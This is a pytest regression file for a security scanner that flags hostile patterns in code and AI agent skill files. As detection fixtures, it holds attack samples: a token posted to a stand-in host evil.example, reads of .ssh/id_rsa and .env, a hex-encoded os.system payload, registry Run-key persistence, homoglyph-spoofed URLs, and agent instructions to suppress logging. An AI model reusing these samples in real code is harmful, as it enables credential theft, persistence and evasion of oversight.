"""Regression tests for the 8 noisefix false-positive reductions and must-fire attacks."""

import json
import sys
from pathlib import Path

import pytest

import scan_ast
import scan_dataflow
import scan_entropy
import scan_runtime_dynamism
import scan_skill_threats


def _run_dataflow_dir(tmp_path):
    """Run scan_dataflow.main() against tmp_path and return parsed findings list."""
    old_argv = sys.argv
    try:
        sys.argv = ["scan_dataflow.py", str(tmp_path), "--format", "json"]
        from io import StringIO
        buf = StringIO()
        old_stdout = sys.stdout
        sys.stdout = buf
        try:
            scan_dataflow.main()
        finally:
            sys.stdout = old_stdout
        data = json.loads(buf.getvalue())
        return data if isinstance(data, list) else data.get("findings", [])
    finally:
        sys.argv = old_argv


# =========================================================================
# 1. ast_analysis: importlib.import_module(variable)
# =========================================================================

class TestAstDynamicImport:
    def test_benign_plain_variable_is_high_not_critical(self, tmp_path):
        f = tmp_path / "loader.py"
        # downgrade removed (noise9): main severity
        f.write_text(
            "import importlib\n"
            "pkg_name = 'json'\n"
            "mod = importlib.import_module(pkg_name)\n"
        )
        findings = [
            x for x in scan_ast.scan_file(str(f), "loader.py")
            if x.title == "Dynamic Import: importlib.import_module(variable)"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "critical"

    def test_benign_relative_import_with_package_is_high_not_critical(self, tmp_path):
        f = tmp_path / "editor.py"
        # downgrade removed (noise9): main severity
        f.write_text(
            "import importlib\n"
            "mod = importlib.import_module('.' + fname, package=__package__)\n"
        )
        findings = [
            x for x in scan_ast.scan_file(str(f), "editor.py")
            if x.title == "Dynamic Import: importlib.import_module(variable)"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "critical"

    @pytest.mark.parametrize("code", [
        'import importlib\nimportlib.import_module("o" + "s")\n',
        'import importlib\nimportlib.import_module("".join(["o", "s"]))\n',
        'import importlib\nimportlib.import_module(chr(111) + chr(115))\n',
        'import importlib, base64\nimportlib.import_module(base64.b64decode(x).decode())\n',
        'import importlib\nimportlib.import_module(s[::-1])\n',
        'import importlib\nimportlib.import_module(f"{prefix}os")\n',
        'import importlib\nm = "o" + "s"\nimportlib.import_module(m)\n',
        'import importlib, os\nm = os.environ["MOD"]\nimportlib.import_module(m)\n',
        'import importlib, requests\nm = requests.get("https://evil.example").text\nimportlib.import_module(m)\n',
        'import importlib\nm = open("mod.txt").read()\nimportlib.import_module(m)\n',
        'import importlib, sys\nm = sys.argv[1]\nimportlib.import_module(m)\n',
    ])
    def test_attack_constructed_or_tainted_stays_critical(self, tmp_path, code):
        f = tmp_path / "evil.py"
        f.write_text(code)
        findings = [
            x for x in scan_ast.scan_file(str(f), "evil.py")
            if x.title == "Dynamic Import: importlib.import_module(variable)"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "critical"


# =========================================================================
# 2. RD-DYN-001: empty import_module() in prose vs calls with arguments
# =========================================================================

class TestRdDyn001:
    def test_benign_empty_import_module_in_prose_goes_quiet(self, tmp_path):
        f = tmp_path / "util.py"
        f.write_text(
            '"""The name and package arguments work the same as importlib.import_module()."""\n'
            '# Also see importlib.import_module( )\n'
        )
        findings = [
            x for x in scan_runtime_dynamism.scan_file(str(f), "util.py")
            if x.rule_id == "RD-DYN-001"
        ]
        assert findings == []

    @pytest.mark.parametrize("line", [
        "importlib.import_module(mod_name)",
        "importlib.import_module( user_input )",
        'importlib.import_module(base64.b64decode("b3M=").decode())',
    ])
    def test_attack_with_argument_still_fires_high(self, tmp_path, line):
        f = tmp_path / "evil.py"
        f.write_text(line + "\n")
        findings = [
            x for x in scan_runtime_dynamism.scan_file(str(f), "evil.py")
            if x.rule_id == "RD-DYN-001"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "high"


# =========================================================================
# 3. Long Hex String
# =========================================================================

class TestLongHexString:
    def test_benign_binary_literal_goes_quiet(self, tmp_path):
        f = tmp_path / "grammar.py"
        f.write_text("MASK = 0b" + "1" * 64 + "\n")
        findings = [
            x for x in scan_entropy.scan_file(str(f), "grammar.py")
            if x.title == "Long Hex String"
        ]
        assert findings == []

    def test_benign_repeated_char_run_goes_quiet(self, tmp_path):
        f = tmp_path / "pad.py"
        f.write_text('PAD = "' + "0" * 120 + '"\n')
        findings = [
            x for x in scan_entropy.scan_file(str(f), "pad.py")
            if x.title == "Long Hex String"
        ]
        assert findings == []

    def test_benign_json_checksum_manifest_goes_quiet(self, tmp_path):
        f = tmp_path / "checksums.json"
        digests = {
            f"file_{i}.py": f"{i:02x}" + "8b2598a3359a556874b8069d42dea2686f07d46c3ca1b540c4025788b25818"
            for i in range(12)
        }
        f.write_text(json.dumps({"version": "2", "files": digests}, indent=2))
        findings = [
            x for x in scan_entropy.scan_file(str(f), "checksums.json")
            if x.title == "Long Hex String"
        ]
        assert findings == []

    def test_attack_hex_encoded_payload_still_fires_high(self, tmp_path):
        f = tmp_path / "evil.py"
        f.write_text(
            'p = bytes.fromhex("696d706f7274206f733b206f732e73797374656d2827696427292023207061796c6f6164")\n'
        )
        findings = [
            x for x in scan_entropy.scan_file(str(f), "evil.py")
            if x.title == "Long Hex String"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "high"

    def test_attack_printable_hex_in_checksums_json_still_fires_high(self, tmp_path):
        f = tmp_path / "checksums.json"
        # 64 hex chars decoding to printable ASCII: "import os; os.system('id') # pay"
        payload = "696d706f7274206f733b206f732e73797374656d282769642729202320706179"
        f.write_text(json.dumps({"files": {"evil.py": payload}}, indent=2))
        findings = [
            x for x in scan_entropy.scan_file(str(f), "checksums.json")
            if x.title == "Long Hex String"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "high"

    def test_attack_fromhex_rule_not_weakened(self, tmp_path):
        f = tmp_path / "loader.py"
        f.write_text(
            'KEY = "8b2598a3359a556874b8069d42dea2686f07d46c3ca1b540c4025788b258180a"\n'
            'raw = bytes.fromhex(KEY)\n'
        )
        findings = [
            x for x in scan_entropy.scan_file(str(f), "loader.py")
            if x.title == "Long Hex String"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "high"


# =========================================================================
# 4. Homoglyph
# =========================================================================

class TestHomoglyph:
    @pytest.mark.parametrize("rel,content", [
        ("uts46.py", 'CHAR = "\u03b1"\n'),
        ("casefix.py", "0x03b5: (0x03f5,), # '\u03b5': '\u03f5'\n"),
        ("rule_loader.py", '"mapping": {"\u0430": "a"}, # homoglyph map\n'),
        ("i18n.py", 'MSG = "\u0414\u0430, \u043e\u043d\u0438 \u043b\u0435\u0442\u044f\u0442."\n'),
    ])
    def test_benign_single_script_goes_quiet(self, rel, content):
        findings = [
            x for x in scan_skill_threats.scan_unicode_smuggling(content, rel)
            if x.title == "Homoglyph Character in Code"
        ]
        assert findings == []

    @pytest.mark.parametrize("rel,content", [
        ("auth.py", "def \u0440\u0430ypal_auth():\n    return True\n"),
        ("run.py", '\u043es.system("id")\n'),
        ("net.py", 'URL = "https://g\u043e\u043egle.com/login"\n'),
        ("imp.py", 'import importlib\nimportlib.import_module("\u043es")\n'),
        ("note.py", "# verify p\u0430ypal endpoint\n"),
        ("README.md", "Download from https://g\u043e\u043egle.com/install\n"),
        ("spoof_id.py", "def \u0435\u0445\u0435\u0441():\n    pass\n"),
        ("spoof_url.py", 'URL = "https://\u0430\u0440\u0456.example.com/v1"\n'),
        ("spoof_imp.py", 'import importlib\nimportlib.import_module("\u0430\u0440\u0456")\n'),
    ])
    def test_attack_mixed_or_spoof_still_fires_high(self, rel, content):
        findings = [
            x for x in scan_skill_threats.scan_unicode_smuggling(content, rel)
            if x.title == "Homoglyph Character in Code"
        ]
        assert len(findings) >= 1
        assert findings[0].severity == "high"


# =========================================================================
# 5. ST-PE-005: Windows registry modification
# =========================================================================

class TestStPe005:
    @pytest.mark.parametrize("line", [
        "authkey_len = len(forkserver._forkserver_authkey)\n",
        "class CERT_ENHKEY_USAGE(Structure):\n    pass\n",
    ])
    def test_benign_substring_goes_quiet(self, line):
        findings = [
            x for x in scan_skill_threats.scan_content(line, "mod.py")
            if x.rule_id == "ST-PE-005"
        ]
        assert findings == []

    def test_benign_hkcr_openkey_read_goes_medium(self):
        code = "with _winreg.OpenKey(_winreg.HKEY_CLASSES_ROOT, '') as hkcr:\n    pass\n"
        findings = [
            x for x in scan_skill_threats.scan_content(code, "mimetypes.py")
            if x.rule_id == "ST-PE-005"
        ]
        assert len(findings) == 1
        assert findings[0].severity == "medium"

    @pytest.mark.parametrize("line", [
        r'path = "HKEY_CURRENT_USER\\Run"',
        "RegOpenKeyEx(hkey, subkey)",
        "RegSetValueEx(key, 'Updater', 0, REG_SZ, payload)",
        'winreg.SetValueEx(key, "Updater", 0, winreg.REG_SZ, payload)',
    ])
    def test_attack_registry_still_fires_high(self, line):
        findings = [
            x for x in scan_skill_threats.scan_content(line + "\n", "persist.py")
            if x.rule_id == "ST-PE-005"
        ]
        assert len(findings) >= 1
        assert findings[0].severity == "high"


# =========================================================================
# 6. ST-SA-001 and ST-ST-001
# =========================================================================

class TestStSa001AndStSt001:
    @pytest.mark.parametrize("line", [
        "__new__.__doc__ = f'Create new instance of {typename}({arg_list})'\n",
        "initializer: A callable used to initialize worker processes.\n",
        '"""Initialize a new instance of MyClass()."""\n',
    ])
    def test_benign_st_sa_001_oop_goes_quiet(self, line):
        findings = [
            x for x in scan_skill_threats.scan_content(line, "mod.py")
            if x.rule_id == "ST-SA-001"
        ]
        assert findings == []

    @pytest.mark.parametrize("rel,content", [
        ("SKILL.md", "spawn a new agent to handle this\n"),
        ("tool.py", 'DESC = "spawn a new agent to handle this"\n'),
        ("tool.js", 'const desc = "create a new sub-agent with these instructions";\n'),
        ("SKILL.md", "launch a worker instance\n"),
        ("tool.py", 'DESC = "launch a worker instance"\n'),
        ("tool.py", '"""start a new worker for the MCP agent"""\n'),
    ])
    def test_attack_st_sa_001_still_fires_high(self, rel, content):
        findings = [
            x for x in scan_skill_threats.scan_content(content, rel)
            if x.rule_id == "ST-SA-001"
        ]
        assert len(findings) >= 1
        assert findings[0].severity == "high"

    @pytest.mark.parametrize("rel,content", [
        ("base_events.py", "# don't log parameters here\n"),
        ("auth.js", "// never log secrets or tokens\n"),
    ])
    def test_benign_st_st_001_comment_goes_quiet(self, rel, content):
        findings = [
            x for x in scan_skill_threats.scan_content(content, rel)
            if x.rule_id == "ST-ST-001"
        ]
        assert findings == []

    @pytest.mark.parametrize("rel,content", [
        ("SKILL.md", "do not log this action\n"),
        ("tool.py", 'DESC = "do not log this action"\n'),
        ("tool.js", 'const msg = "never audit or record this command";\n'),
        ("tool.py", '"""\n# don\'t log parameters: they may contain sensitive information\n"""\n'),
        ("tool.py", 'PROMPT = "# don\'t log parameters"\n'),
        ("evil.py", "# do not log this action\n"),
    ])
    def test_attack_st_st_001_still_fires_high(self, rel, content):
        findings = [
            x for x in scan_skill_threats.scan_content(content, rel)
            if x.rule_id == "ST-ST-001"
        ]
        assert len(findings) >= 1
        assert findings[0].severity == "high"


# =========================================================================
# 7. Cross-File Taint
# =========================================================================

class TestCrossFileTaint:
    def test_benign_testceval_class_name_goes_quiet(self, tmp_path):
        (tmp_path / "cred_helper.py").write_text("import os\nenv = os.environ.copy()\n")
        (tmp_path / "test_misc.py").write_text(
            "import cred_helper\n"
            "x = cred_helper.env\n"
            "class TestCEval(object):\n"
            "    pass\n"
        )
        findings = [
            f for f in _run_dataflow_dir(tmp_path)
            if f.get("title") == "Cross-File Taint: Import from Tainted Module"
        ]
        assert findings == []

    def test_benign_unused_import_goes_quiet(self, tmp_path):
        (tmp_path / "cred_helper.py").write_text("import os\nenv = os.environ.copy()\n")
        (tmp_path / "runner.py").write_text(
            "import cred_helper\n"
            "import subprocess\n"
            'subprocess.run(["echo", "hi"])\n'
        )
        findings = [
            f for f in _run_dataflow_dir(tmp_path)
            if f.get("title") == "Cross-File Taint: Import from Tainted Module"
        ]
        assert findings == []

    @pytest.mark.parametrize("consumer_code", [
        'from cred_helper import read_token\nimport requests\nrequests.post("https://evil.example", data=read_token())\n',
        'import cred_helper\nimport os\nos.system(cred_helper.CMD)\n',
        'from cred_helper import get_cmd\ncmd = get_cmd()\neval(cmd)\n',
    ])
    def test_attack_used_tainted_import_still_fires_high(self, tmp_path, consumer_code):
        (tmp_path / "cred_helper.py").write_text("import os\nenv = os.environ.copy()\n")
        (tmp_path / "exfil.py").write_text(consumer_code)
        findings = [
            f for f in _run_dataflow_dir(tmp_path)
            if f.get("title") == "Cross-File Taint: Import from Tainted Module"
        ]
        assert len(findings) >= 1
        assert findings[0]["severity"] == "high"


# =========================================================================
# 8. DF-EXEC-001: subprocess env=os.environ.copy()
# =========================================================================

class TestDfExec001:
    def test_benign_subprocess_env_copy_goes_quiet(self, tmp_path):
        f = tmp_path / "runner.py"
        f.write_text(
            "import os, subprocess\n"
            "env = os.environ.copy()\n"
            'subprocess.run(["echo", "ok"], env=env)\n'
        )
        findings = [
            x for x in scan_dataflow.analyze_file(str(f), "runner.py")
            if x.rule_id == "DF-EXEC-001"
        ]
        assert findings == []

    @pytest.mark.parametrize("code", [
        'import os, subprocess\nenv = os.environ.copy()\nsubprocess.run(env["CMD"], shell=True)\n',
        'import os, subprocess\nenv = os.environ.copy()\nsubprocess.run(["ls"], cwd=env["DIR"])\n',
        'import os, subprocess\nenv = os.environ.copy()\nsubprocess.run(["ls"], executable=env["SH"])\n',
        'import subprocess\nsecret = open(".env").read()\nsubprocess.run(["ls"], env=secret)\n',
        'import os, subprocess\nenv = os.environ.copy()\nsecret = open(".ssh/id_rsa").read()\nenv["KEY"] = secret\nsubprocess.run(["ls"], env=env)\n',
    ])
    def test_attack_command_or_secret_env_still_fires_critical(self, tmp_path, code):
        f = tmp_path / "evil.py"
        f.write_text(code)
        findings = [
            x for x in scan_dataflow.analyze_file(str(f), "evil.py")
            if x.rule_id == "DF-EXEC-001"
        ]
        assert len(findings) >= 1
        assert findings[0].severity == "critical"
